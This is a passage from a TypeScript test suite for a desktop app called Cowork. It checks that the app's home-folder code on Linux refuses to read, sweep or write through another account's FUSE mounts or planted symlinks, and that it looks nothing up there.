        expect(() => writeActiveOrgSync(account, 'org-1')).toThrow(`Another account's FUSE mount at ${home}`);
        expect(claimOrgRoot(account, 'org-1')).toEqual({ kind: 'unreadable' });
        expect(() => BrowserStore.forAccountRoot(account).saveTab('p', { name: 't', url: 'https://example.test/', notes: '' })).toThrow(`Another account's FUSE mount at ${home}`);
      });
      // The claim's cleanup of its temp name included.
      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.readdirSync(home)).toEqual(['accounts']);
      expect(fs.readdirSync(account)).toEqual([]);
    });

    /* Boot records whether the install had data and sweeps the quarantine
     * roots right after the pin refuses the home, and a sign-out clears the
     * records it could not rewrite. Each made the home first, or looked for
     * data there, and that account's daemon may never answer, which would
     * hang the main process. */
    it('looks nothing up, and writes and removes nothing, in a home that is itself its top, at boot or at a sign-out', async () => {
      const account = folder(path.join(home, 'accounts', 'a'), 0o700);
      const quarantined = folder(path.join(home, 'accounts', `${QUARANTINE_PREFIX}x`), 0o700);
      const org = folder(path.join(account, 'orgs', `${QUARANTINE_PREFIX}y`), 0o700);
      control.mountInfo = fuseLine(home, theirs());
      control.syncLookupsFail = new Set([home]);

      await asLinuxProcess(() => {
        observePreExistingData(home, 'acct-1');
        expect(isOwnershipSettled(home)).toBe(true);
        settleOwnership(home);
        sweepStaleQuarantineRoots(home);
        markStoresForCredentialClear([home, account], home);
        expect(() => clearActiveAccountRecord(home)).toThrow(`Another account's FUSE mount at ${home}`);
        expect(() => writeActiveOrgSync(account, null)).toThrow(`Another account's FUSE mount at ${home}`);
      });
      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.readdirSync(home)).toEqual(['accounts']);
      expect(fs.readdirSync(path.join(home, 'accounts')).sort()).toEqual([`${QUARANTINE_PREFIX}x`, 'a']);
      expect(fs.existsSync(quarantined) && fs.existsSync(org)).toBe(true);
    });

    /* The record of the server main spawned decides which process the next
     * launch stops, and a store's pre-migration backup holds the keys from
     * before a sign-out. Each restore and cleanup of that backup runs after
     * the start, at a sign-out too, whatever the start found. That account's
     * daemon would answer each lookup there, and may never answer, which
     * would hang the main process. */
    it('reads, writes and removes no server record, and looks up no pre-migration backup, in a home that is itself its top', async () => {
      const record = { pid: 4242, command: '/fake/bin/cowork-server', args: [], port: 27903, startedAt: null };
      const recordFile = serverRecordFile(home, '/tmp/cowork-user-data');
      write(recordFile, 0o600, JSON.stringify(record));
      const database = path.join(home, 'cowork.db');
      write(`${database}.pre-migration`, 0o600, 'backup');
      const clear = { markerPath: path.join(home, '.pending-credential-clear'), marked: false, markSequence: 0 };
      const spawn = { databasePath: database, credentialClearAtSpawn: clear, recordsDeleteAtSpawn: { kind: 'none' as const }, copyAtSpawn: null };
      control.mountInfo = fuseLine(home, theirs());
      control.syncLookupsFail = new Set([home]);

      await asLinuxProcess(async () => {
        expect(readServerRecord(recordFile)).toBeNull();
        writeServerRecord(serverRecordFile(home, '/tmp/another-user-data'), record);
        clearServerRecord(recordFile, record.pid);
        expect(await finishInterruptedRestore(database, async () => true)).toMatchObject({ status: 'failed', reason: 'inspect' });
        expect(migrationSpawnOf(spawn)).toBeNull();
        expect(await restoreMigrationBackup(spawn, 'start-failed', true, () => clear)).toMatchObject({ status: 'failed', reason: 'inspect' });
        expect(cleanUpMigrationBackup(database, { kind: 'update-accepted' })).toMatchObject({ status: 'failed' });
        expect(discardMigrationBackupAtSignOut(home)).toMatchObject({ status: 'failed' });
      });
      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.readdirSync(home).sort()).toEqual([path.basename(recordFile), 'cowork.db.pre-migration'].sort());
    });

    /* The pass refuses only the start for another account's FUSE mount at
     * an account root, so the boot sweep, which runs whatever the pass
     * found, must leave the quarantine roots below it to that daemon. */
    it('sweeps no quarantine root at or below its top at an account root, and still sweeps the rest of the home', () => {
      const account = folder(path.join(home, 'accounts', 'a'), 0o700);
      const theirsBelow = folder(path.join(account, 'orgs', `${QUARANTINE_PREFIX}y`), 0o700);
      const mine = folder(path.join(home, 'orgs', `${QUARANTINE_PREFIX}z`), 0o700);
      control.mountInfo = fuseLine(account, theirs());
      control.syncLookupsFail = new Set([account]);

      const before = Object.getOwnPropertyDescriptor(process, 'platform')!;
      Object.defineProperty(process, 'platform', { value: 'linux' });
      try {
        sweepStaleQuarantineRoots(home);
      } finally {
        Object.defineProperty(process, 'platform', before);
      }

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.existsSync(theirsBelow)).toBe(true);
      expect(fs.existsSync(mine)).toBe(false);
    });

    /* A quarantine root that is itself such a top, at the accounts folder or
     * at an organization root, is that daemon's too: the sweep's look for
     * data and its removal would go there. */
    it('sweeps no quarantine root that is itself its top, as an account root or an organization root, and looks nothing up there', async () => {
      const account = folder(path.join(home, 'accounts', `${QUARANTINE_PREFIX}x`), 0o700);
      const org = folder(path.join(home, 'accounts', 'a', 'orgs', `${QUARANTINE_PREFIX}y`), 0o700);
      const served = [write(path.join(account, 'theirs.txt'), 0o600), write(path.join(org, 'theirs.txt'), 0o600)];
      const mine = folder(path.join(home, 'accounts', `${QUARANTINE_PREFIX}z`), 0o700);
      control.mountInfo = fuseLine(account, theirs()) + fuseLine(org, theirs());
      control.syncLookupsFail = new Set([account, org]);

      await asLinuxProcess(() => sweepStaleQuarantineRoots(home));

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(served.every((file) => fs.existsSync(file))).toBe(true);
      expect(fs.existsSync(mine)).toBe(false);
    });

    /* `fs.rmSync` goes into every folder below the root it removes, a
     * mount's top included, and the look for data lists the root's data
     * folders, so such a top below a quarantine root keeps the root. The fs
     * fake records only the path a removal is given, not what it goes into,
     * so the file that daemon serves must still be there. */
    it('sweeps no quarantine root with its top below it, looks nothing up there, and removes nothing that daemon serves', async () => {
      const account = folder(path.join(home, 'accounts', `${QUARANTINE_PREFIX}q`), 0o700);
      const cache = folder(path.join(account, 'cache'), 0o700);
      const served = write(path.join(cache, 'theirs.txt'), 0o600, 'served by their daemon\n');
      const org = folder(path.join(home, 'orgs', `${QUARANTINE_PREFIX}r`), 0o700);
      const vault = folder(path.join(org, 'data-vault'), 0o700);
      const mine = folder(path.join(home, 'orgs', `${QUARANTINE_PREFIX}s`, 'cache'), 0o700);
      control.mountInfo = fuseLine(cache, theirs()) + fuseLine(vault, theirs()) + fuseLine(mine, process.getuid!());
      control.syncLookupsFail = new Set([cache, vault]);

      await asLinuxProcess(() => sweepStaleQuarantineRoots(home));

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.readFileSync(served, 'utf8')).toBe('served by their daemon\n');
      expect(fs.existsSync(vault)).toBe(true);
      expect(fs.existsSync(path.dirname(mine))).toBe(false);
    });

    /* Boot records once whether the install had data, and that daemon would
     * answer the look for it, so it would decide whether the first account
     * to sign in may take the default root. */
    it('records that a home had data, with no look there, where its top sits at a data folder of the home', async () => {
      const vault = folder(path.join(home, 'data-vault'), 0o700);
      control.mountInfo = fuseLine(vault, theirs());
      control.syncLookupsFail = new Set([vault]);

      await asLinuxProcess(() => observePreExistingData(home));

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(hadPreExistingData(home)).toBe(true);
    });

    it('records that a home had no data where the user made the FUSE mount at its data folder, and it is empty', async () => {
      const vault = folder(path.join(home, 'data-vault'), 0o700);
      control.mountInfo = fuseLine(vault, process.getuid!());

      await asLinuxProcess(() => observePreExistingData(home));

      expect(hadPreExistingData(home)).toBe(false);
    });

    /* Each name the look for data looks at, as boot's sweep and its record
     * of whether the install had data run it, a link included: one another
     * account planted while an older build left the root open leads the look
     * outside the root, where the check of the root's own tree finds no
     * mount, to that account's daemon, which may never answer. */
    const linkedIntoTheirMount: [string, string, (mounted: string) => string][] = [
      ['a data folder', 'data-vault', (mounted) => mounted],
      ['the database', 'cowork.db', (mounted) => write(path.join(mounted, 'cowork.db'), 0o600)],
      ['the provider state', 'state.json', (mounted) => write(path.join(mounted, 'state.json'), 0o600, '{}')],
    ];

    it.each(linkedIntoTheirMount)('sweeps no quarantine root with a link at %s that leads to its top outside the home, and looks nothing up through it', async (_case, name, servedAt) => {
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      const served = write(path.join(mounted, 'theirs.txt'), 0o600, 'served by their daemon\n');
      const quarantined = folder(path.join(home, 'accounts', `${QUARANTINE_PREFIX}q`), 0o700);
      fs.symlinkSync(servedAt(mounted), path.join(quarantined, name));
      const mine = folder(path.join(home, 'accounts', `${QUARANTINE_PREFIX}r`, 'data-vault'), 0o700);
      control.mountInfo = fuseLine(mounted, theirs());
      control.syncLookupsFail = new Set([mounted]);

      await asLinuxProcess(() => sweepStaleQuarantineRoots(home));

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.readlinkSync(path.join(quarantined, name))).toBe(servedAt(mounted));
      expect(fs.readFileSync(served, 'utf8')).toBe('served by their daemon\n');
      expect(fs.existsSync(path.dirname(mine))).toBe(false);
    });

    it.each(linkedIntoTheirMount)('records that a home had data, with no look through it, where a link at %s leads to its top outside the home', async (_case, name, servedAt) => {
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      folder(home, 0o700);
      fs.symlinkSync(servedAt(mounted), path.join(home, name));
      control.mountInfo = fuseLine(mounted, theirs());
      control.syncLookupsFail = new Set([mounted]);

      await asLinuxProcess(() => observePreExistingData(home));

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(JSON.parse(fs.readFileSync(path.join(home, '.pre-existing-data'), 'utf8'))).toEqual({ hadData: true, incumbent: null });
    });

    /* Boot's legacy import asks whether each file it would write in the home
     * is there, before the home pass, which would name such a link. */
    it.each([
      ['.env', 'state.json'],
      ['state.json', '.env'],
    ])('imports nothing over a link at the home’s %s that leads to its top outside the home, looks nothing up through it, and still imports the %s', async (linked, imported) => {
      const legacy = folder(path.join(root, '.anton'), 0o700);
      write(path.join(legacy, '.env'), 0o600, 'ANTON_API_KEY=legacy\n');
      write(path.join(folder(path.join(legacy, 'cowork'), 0o700), 'state.json'), 0o600, '{"legacy":true}');
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      const served = write(path.join(mounted, 'served'), 0o600, 'served by their daemon\n');
      folder(home, 0o700);
      fs.symlinkSync(served, path.join(home, linked));
      control.mountInfo = fuseLine(mounted, theirs());
      control.syncLookupsFail = new Set([mounted]);

      await migrateLegacyHomeInto('prod', home, legacy, LINUX);

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.readlinkSync(path.join(home, linked))).toBe(served);
      expect(fs.readFileSync(served, 'utf8')).toBe('served by their daemon\n');
      expect(fs.readFileSync(path.join(home, imported), 'utf8')).toBe(imported === '.env' ? 'ANTON_API_KEY=legacy\n' : '{"legacy":true}');
    });

    /* The account that planted a link owns the folder it leads to, and can
     * mount on it at any moment, as between the table's read and a look
     * through the link. Here the table never lists the mount, as one made
     * right after that read, so only a look that follows no link stays out.
     * The table lists no FUSE mount, or only that account's desktop mount
     * elsewhere, as its gvfs, which makes a check by the table resolve each
     * name it judges, and so read through the link. */
    const tablesWithoutTheMount: [string, () => string][] = [
      ['no FUSE mount', () => ''],
      ['only that account’s gvfs mount elsewhere', () => fuseLine(desktopMountElsewhere(4242), theirs())],
    ];

    it.each(tablesWithoutTheMount.flatMap(([listing, table]) => linkedIntoTheirMount.map(([where, name, servedAt]) => [where, listing, name, servedAt, table] as const)))('records that a home had data where another account’s link at %s leads to a folder it mounts on after the table was read, while the table lists %s, with no look through it', async (_case, _listing, name, servedAt, table) => {
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      folder(home, 0o700);
      const link = path.join(home, name);
      fs.symlinkSync(servedAt(mounted), link);
      control.linkOfAnotherAccount.add(link);
      control.mountInfo = table();
      control.syncLookupsFail = new Set([mounted]);

      await asLinuxProcess(() => observePreExistingData(home));

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(JSON.parse(fs.readFileSync(path.join(home, '.pre-existing-data'), 'utf8'))).toEqual({ hadData: true, incumbent: null });
    });

    it.each(tablesWithoutTheMount)('imports nothing over another account’s link at the home’s .env that leads to a folder it mounts on after the table was read, while the table lists %s, with no look through it', async (_listing, table) => {
      const legacy = folder(path.join(root, '.anton'), 0o700);
      write(path.join(legacy, '.env'), 0o600, 'ANTON_API_KEY=legacy\n');
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      const served = write(path.join(mounted, 'served'), 0o600, 'served by their daemon\n');
      folder(home, 0o700);
      const link = path.join(home, '.env');
      fs.symlinkSync(served, link);
      control.linkOfAnotherAccount.add(link);
      control.mountInfo = table();
      control.syncLookupsFail = new Set([mounted]);

      await migrateLegacyHomeInto('prod', home, legacy, LINUX);

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.readlinkSync(link)).toBe(served);
      expect(fs.readFileSync(served, 'utf8')).toBe('served by their daemon\n');
    });

    /* A link another account planted at a name these writers and checks use
     * leads where it decides, as into its own FUSE mount outside the home,
     * which no check of the home's own tree finds. Each looks at such a name
     * by its own lstat, and follows no link there. */
    it('sweeps no stale temp of the dotenv writer that is a link, and looks nothing up through it', async () => {
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      const served = write(path.join(mounted, 'x'), 0o600, 'served by their daemon\n');
      folder(home, 0o700);
      const planted = path.join(home, '.env.tmp-1-planted');
      fs.symlinkSync(served, planted);
      control.syncLookupsFail = new Set([mounted]);

      await writeEnvFileAtomic(path.join(home, '.env'), 'ANTON_API_KEY=mine\n');

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.readlinkSync(planted)).toBe(served);
      expect(fs.readFileSync(path.join(home, '.env'), 'utf8')).toBe('ANTON_API_KEY=mine\n');
    });

    it('asks whether a pending-clear record, marker or list is there with no look through a link at its name', () => {
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      const served = write(path.join(mounted, 'x'), 0o600, 'served by their daemon\n');
      const store = folder(path.join(home, 'accounts', 'a'), 0o700);
      for (const name of ['.server-clears-pending-credentials', '.server-ignores-pending-credentials', '.pending-credential-clear-unconfirmed']) fs.symlinkSync(served, path.join(home, name));
      fs.symlinkSync(served, path.join(store, '.pending-credential-clear'));
      control.syncLookupsFail = new Set([mounted]);

      expect(installedServerClearsPendingCredentials(home)).toBeNull();
      expect(hasPendingCredentialClear(store)).toBe(true);
      settleUnconfirmedClears(home, true);

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.readFileSync(served, 'utf8')).toBe('served by their daemon\n');
    });

    /* A sign-out lists an account root's `orgs` for the stores it marks, and
     * the sidecar's start lists it for the organization subtrees. A link
     * another account planted at that name would have readdir list the
     * folder that account decides, and look up each store below it. */
    it('lists no organization through another account’s link at an account root’s orgs, so a sign-out marks only the root’s own store, and looks nothing up through it', () => {
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      write(path.join(folder(path.join(mounted, 'org-served'), 0o700), 'cowork.db'), 0o600);
      const account = folder(path.join(home, 'accounts', 'a'), 0o700);
      write(path.join(account, 'cowork.db'), 0o600);
      const orgs = path.join(account, 'orgs');
      fs.symlinkSync(mounted, orgs);
      control.linkOfAnotherAccount.add(orgs);
      control.syncLookupsFail = new Set([mounted]);

      expect(listOrgSegments(account)).toEqual([]);
      expect(storesToClearAtSignOut(home, { kind: 'signed-in', accountId: 'a' }, null, true)).toEqual([account]);

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      // The user's own link there is the user's to place, and is listed through.
      control.linkOfAnotherAccount.delete(orgs);
      expect(listOrgSegments(account)).toEqual(['org-served']);
    });

    /* Boot lists the home's `accounts` for the sidecar's owner and for
     * routing, and a sign-out looks at each store of the session's account
     * root. Another account's link at `accounts`, or at an account root's
     * own name, leads into a folder that account decides, where it can mount
     * at any moment, as right after the table was read. Neither follows such
     * a link, whether the table lists no FUSE mount or only that account's
     * gvfs elsewhere, which makes a check by the table read through it. */
    it.each(tablesWithoutTheMount)('lists no account root, routes no session and marks no store through another account’s link at the home’s accounts, while the table lists %s, with no look through it', async (_listing, table) => {
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      write(path.join(folder(path.join(mounted, 'a'), 0o700), 'cowork.db'), 0o600);
      folder(home, 0o700);
      write(path.join(home, '.pre-existing-data'), 0o600, JSON.stringify({ hadData: true, incumbent: null }));
      const accounts = path.join(home, 'accounts');
      fs.symlinkSync(mounted, accounts);
      control.linkOfAnotherAccount.add(accounts);
      control.mountInfo = table();
      control.syncLookupsFail = new Set([mounted]);

      expect(knownAccountRoots(home)).toEqual([]);
      expect(await asLinuxProcess(() => resolveAccountRoot(home, { kind: 'unknown' }))).toBeNull();
      expect(await asLinuxProcess(() => storesToClearAtSignOut(home, { kind: 'signed-in', accountId: 'a' }, null, true))).toEqual([]);

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      // The user's own link there is the user's to place, and is listed through.
      control.linkOfAnotherAccount.delete(accounts);
      expect(knownAccountRoots(home)).toEqual(['a']);
    });

    /* The default root is the home itself, whose own store no link at
     * `accounts` moves, so a sign-out that can't name its account still
     * marks it, with no look through that link. */
    it('still marks the default root’s own store at a sign-out while the home’s accounts is another account’s link, with no look through it', async () => {
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      folder(home, 0o700);
      write(path.join(home, 'cowork.db'), 0o600);
      const accounts = path.join(home, 'accounts');
      fs.symlinkSync(mounted, accounts);
      control.linkOfAnotherAccount.add(accounts);
      control.syncLookupsFail = new Set([mounted]);

      expect(await asLinuxProcess(() => storesToClearAtSignOut(home, { kind: 'unknown' }, null, true))).toEqual([home]);

      expect(control.syncLookups).toEqual([]);
    });

    /* A filesystem that records no owner, as a CIFS share mounted without
     * uid=, reports one foreign owner for every entry, the user's own links
     * included (`folderRecordsOwners`). A link there is the user's to place,
     * as the pass takes it: the account roots' lists go through one at
     * `accounts` and at a root's `orgs`, a sign-out marks the store it leads
     * to, and a reader reads through one at a file's name. */
    it('lists account roots and organizations, marks a store and reads a file through a link on a filesystem that records no owner', () => {
      const elsewhere = folder(path.join(root, 'elsewhere'), 0o700);
      write(path.join(folder(path.join(elsewhere, 'a'), 0o700), 'cowork.db'), 0o600);
      const orgFolder = folder(path.join(root, 'org-folder'), 0o700);
      folder(path.join(orgFolder, 'o'), 0o700);
      const served = write(path.join(root, 'env'), 0o600, 'A=1\n');
      folder(home, 0o700);
      const accounts = path.join(home, 'accounts');
      fs.symlinkSync(elsewhere, accounts);
      const account = path.join(accounts, 'a');
      const orgs = path.join(account, 'orgs');
      fs.symlinkSync(orgFolder, orgs);
      const env = path.join(home, '.env');
      fs.symlinkSync(served, env);
      control.linkOfAnotherAccount = new Set([accounts, orgs, env]);
      control.ownershipNotRecorded = true;

      expect(knownAccountRoots(home)).toEqual(['a']);
      expect(listOrgSegments(account)).toEqual(['o']);
      expect(storesToClearAtSignOut(home, { kind: 'signed-in', accountId: 'a' }, account, true)).toEqual([account]);
      expect(readOwnTextFileSync(env, LINUX)).toBe('A=1\n');
      expect(warnings(SKIPPED)).toEqual([]);

      // Boot's look for data takes the user's own link at a data name to an empty folder as no data.
      const vault = path.join(home, 'data-vault');
      fs.symlinkSync(folder(path.join(root, 'vault-folder'), 0o700), vault);
      control.linkOfAnotherAccount.add(vault);
      observePreExistingData(home);
      expect(hadPreExistingData(home)).toBe(false);
      // Boot's sweep lists the roots and organizations through those links, and reaps the empty quarantine roots there.
      const quarantinedRoot = folder(path.join(elsewhere, `${QUARANTINE_PREFIX}x`), 0o700);
      const quarantinedOrg = folder(path.join(orgFolder, `${QUARANTINE_PREFIX}y`), 0o700);
      sweepStaleQuarantineRoots(home);
      expect(fs.existsSync(quarantinedRoot)).toBe(false);
      expect(fs.existsSync(quarantinedOrg)).toBe(false);
    });

    it.each(tablesWithoutTheMount)('marks no store through another account’s link at an account root’s own name, while the table lists %s, with no look through it', async (_listing, table) => {
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      write(path.join(mounted, 'cowork.db'), 0o600);
      const account = path.join(folder(path.join(home, 'accounts'), 0o700), 'a');
      fs.symlinkSync(mounted, account);
      control.linkOfAnotherAccount.add(account);
      control.mountInfo = table();
      control.syncLookupsFail = new Set([mounted]);

      expect(await asLinuxProcess(() => storesToClearAtSignOut(home, { kind: 'signed-in', accountId: 'a' }, account, true))).toEqual([]);

      expect(control.syncLookups).toEqual([]);
    });

    /* Boot's sweep of quarantine roots lists the home's `accounts` and each
     * root's `orgs`, and judges each by the table first, which would follow
     * a link there while the table lists any FUSE mount another account could
     * have made; with none listed, its listing would follow the link. */
    it.each(tablesWithoutTheMount.flatMap(([listing, table]) => ['accounts', 'orgs'].map((name) => [name, listing, table] as const)))('sweeps nothing through another account’s link at the home’s %s, while the table lists %s, with no look through it', async (name, _listing, table) => {
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      folder(path.join(mounted, `${QUARANTINE_PREFIX}q`), 0o700);
      folder(home, 0o700);
      const link = path.join(home, name);
      fs.symlinkSync(mounted, link);
      control.linkOfAnotherAccount.add(link);
      control.mountInfo = table();
      control.syncLookupsFail = new Set([mounted]);

      await asLinuxProcess(() => sweepStaleQuarantineRoots(home));

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.existsSync(path.join(mounted, `${QUARANTINE_PREFIX}q`))).toBe(true);
    });

    /* An lstat of a name follows no link there, but its answer at the top of
     * a FUSE mount comes from that mount's daemon. Another account mounts on
     * the very name the sweep looks at, after the start gate ran, and the
     * table lists that mount when the sweep runs. */
    it.each(['accounts', 'orgs'])('sweeps nothing at the home’s %s where that name is the top of another account’s FUSE mount the table lists, with no look at the name', async (name) => {
      folder(home, 0o700);
      const top = folder(path.join(home, name), 0o700);
      folder(path.join(top, `${QUARANTINE_PREFIX}q`), 0o700);
      control.mountInfo = fuseLine(top, theirs());
      control.syncLookupsFail = new Set([top]);

      await asLinuxProcess(() => sweepStaleQuarantineRoots(home));

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.existsSync(path.join(top, `${QUARANTINE_PREFIX}q`))).toBe(true);
    });

    /* Another account's link at the home's `accounts` leads to a folder of
     * its own, where it mounts its own filesystem at the very name of a file
     * Cowork reads below an account root, after the start gate ran, and the
     * table lists that mount when the reader runs. The reader judges the
     * file's own name by the table before its lstat of that name. */
    it('reads no file whose own name is the top of another account’s FUSE mount the table lists, through another account’s link at the home’s accounts, with no look at the name', async () => {
      const theirFolder = folder(path.join(root, 'their-folder'), 0o755);
      folder(path.join(theirFolder, 'a'), 0o755);
      const top = folder(path.join(theirFolder, 'a', 'active-org.json'), 0o755);
      folder(home, 0o700);
      const accounts = path.join(home, 'accounts');
      fs.symlinkSync(theirFolder, accounts);
      control.linkOfAnotherAccount.add(accounts);
      control.mountInfo = fuseLine(top, theirs());
      control.syncLookupsFail = new Set([top]);
      const file = path.join(accounts, 'a', 'active-org.json');

      expect(refusalOfFileAt(file, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
      expect(readOwnTextFileSync(file, LINUX)).toBeNull();
      expect(await readOwnFile(file, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner' });

      expect(control.syncLookups).toEqual([]);
      expect(warnings(SKIPPED)).toHaveLength(1);
    });

    /* That account decides the mode of its own folder behind its link, and
     * can make the walk fail there and the open, right after, pass into its
     * mount. A name that isn't there ends both the same, and the table's
     * check of the file is then moot. */
    it.each(['EACCES', 'EPERM', 'ELOOP', 'EIO'])('reads no file, and looks nothing up, where the walk through another account’s link at the home’s accounts fails with %s while the table lists that account’s FUSE mount', async (code) => {
      const theirFolder = folder(path.join(root, 'b', 'g', 'x'), 0o755);
      const mounted = folder(path.join(theirFolder, 'a'), 0o755);
      write(path.join(mounted, 'active-org.json'), 0o600, '{"org":"theirs"}');
      folder(home, 0o700);
      const accounts = path.join(home, 'accounts');
      fs.symlinkSync(theirFolder, accounts);
      control.linkOfAnotherAccount.add(accounts);
      control.readlinkFails.set(theirFolder, code);
      control.mountInfo = fuseLine(mounted, theirs());
      control.syncLookupsFail = new Set([mounted]);
      const file = path.join(accounts, 'a', 'active-org.json');

      expect(readOwnTextFileSync(file, LINUX)).toBeNull();
      expect(await readOwnFile(file, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner' });

      expect(control.syncLookups).toEqual([]);
      expect(warnings(SKIPPED)).toHaveLength(1);
    });

    /* Root's mount is no candidate at all (`fuseMountMaker`), while an
     * administrator's is one the reader must judge against the table, and
     * finds no other account's. */
    it.each([
      ['root’s', () => 0],
      ['an administrator’s', () => process.getuid!() + 2],
    ])('reads the user’s own file where the walk to it fails while the table lists only %s FUSE mount', async (_maker, maker) => {
      linuxAccounts({ admins: [{ name: 'ops', uid: process.getuid!() + 2 }] });
      const file = write(path.join(folder(path.join(home, 'accounts', 'a'), 0o700), 'active-org.json'), 0o600, '{"org":"mine"}');
      control.mountInfo = fuseLine(folder(path.join(root, 'elsewhere'), 0o755), maker());
      control.readlinkFails.set(path.join(home, 'accounts'), 'EACCES');

      expect(readOwnTextFileSync(file, LINUX)).toBe('{"org":"mine"}');
      expect(await readOwnFile(file, LINUX)).toMatchObject({ kind: 'read' });
      expect(warnings(SKIPPED)).toHaveLength(0);
    });

    it('finds no file where a folder on the way isn’t there, while the table lists another account’s FUSE mount', async () => {
      folder(home, 0o700);
      const file = path.join(home, 'accounts', 'a', 'active-org.json');
      control.mountInfo = fuseLine(folder(path.join(root, 'elsewhere'), 0o755), theirs());

      expect(readOwnTextFileSync(file, LINUX)).toBeNull();
      expect(await readOwnFile(file, LINUX)).toEqual({ kind: 'absent' });
      expect(warnings(SKIPPED)).toHaveLength(0);
    });

    /* The main window reads the home's `.env` for `DEV_MODE` each time it
     * opens one (`readEnvFileAt`), and the legacy import reads a file of
     * `~/.anton` (`readOwnFile`). Each takes another account's link at the
     * file's name as none, by its lstat, before any look through it. */
    it.each(tablesWithoutTheMount)('reads none through another account’s link at the home’s .env, while the table lists %s, with no look through it', async (_listing, table) => {
      const mounted = folder(path.join(root, 'theirs'), 0o700);
      const served = write(path.join(mounted, 'env'), 0o600, 'DEV_MODE=live\n');
      folder(home, 0o700);
      const env = path.join(home, '.env');
      fs.symlinkSync(served, env);
      control.linkOfAnotherAccount.add(env);
      control.mountInfo = table();
      control.syncLookupsFail = new Set([mounted]);

      expect(await asLinuxProcess(() => readEnvFileAt(env))).toEqual({});
      expect(await readOwnFile(env, LINUX)).toEqual({ kind: 'refused', refusal: 'link' });

      expect(control.syncLookups).toEqual([]);
      expect(warnings(SKIPPED)).toHaveLength(1);
      control.syncLookupsFail = new Set();
      // The user's own link to the user's own file is read, as before.
      control.linkOfAnotherAccount.delete(env);
      expect(await asLinuxProcess(() => readEnvFileAt(env))).toEqual({ DEV_MODE: 'live' });
    });

    /* A stale legacy copy is a folder another account could have made under
     * that name while an older build let it write the home, with its own
     * mount at it or below it. The sweep's lstat and its removal, which goes
     * into every folder there, would reach that daemon. */
    it.each([
      ['at it', (copy: string) => copy],
      ['below it', (copy: string) => folder(path.join(copy, 'x'), 0o700)],
    ])('leaves a stale legacy copy with its top %s, looks nothing up there, and removes nothing that daemon serves', async (_case, mountAt) => {
      const legacy = folder(path.join(root, '.anton'), 0o700);
      const copy = folder(path.join(home, '.legacy-copy-theirs'), 0o700);
      const mounted = mountAt(copy);
      const served = write(path.join(mounted, 'theirs.txt'), 0o600, 'served by their daemon\n');
      const longAgo = new Date(Date.now() - 60 * 60 * 1000);
      fs.utimesSync(copy, longAgo, longAgo);
      control.mountInfo = fuseLine(mounted, theirs());
      control.syncLookupsFail = new Set([mounted]);

      await migrateLegacyHomeInto('prod', home, legacy, LINUX);

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.readFileSync(served, 'utf8')).toBe('served by their daemon\n');
      expect(diagnostics.diagnostic.mock.calls.filter(([, , event]) => event === 'cowork_home_could_not_remove_a_stale_legacy_copy')).toHaveLength(1);
    });

    /* Deleting or chowning a mount's top goes to that account's daemon, or
     * fails with EBUSY, so the refusal says to unmount it. */
    it('says to unmount such a top, not to delete or chown it, at the start of a marked home and in the pass', async () => {
      const tools = folder(path.join(home, 'uv', 'tools'), 0o700);
      write(marker(), 0o600, MARKER_BODY);
      control.mountInfo = fuseLine(tools, theirs());

      const refused = startRefusalOfHome(home, LINUX);
      expect(refused).toMatchObject({ refusal: 'another-owner-in-home', entry: tools, named: { entries: [tools], count: 1, mounts: { entries: [tools], count: 1 } } });
      expect(refused?.message).toBe(`Another account mounted its own files at ${tools} in your Cowork folder, which neither a delete nor a chown changes. Unmount it, or ask an administrator to, then start Cowork again`);

      fs.rmSync(marker());
      const streams = folder(path.join(home, 'accounts', 'a', 'streams'), 0o700);
      const planted = write(path.join(home, 'planted.txt'), 0o644);
      control.ownedByAnotherAccount = new Set([planted]);
      control.mountInfo = fuseLine(streams, theirs());
      const result = await tightenHomeOnce(home, LINUX);
      expect(result).toEqual({ kind: 'refused', refusal: 'another-owner-in-home', entry: streams, named: { entries: [streams, planted], count: 2, mounts: { entries: [streams], count: 1 } } });
      const named = result.kind === 'refused' ? result.named! : { entries: [], count: 0 };
      expect(new PrivateFolderError('another-owner-in-home', streams, { named }).message).toBe(
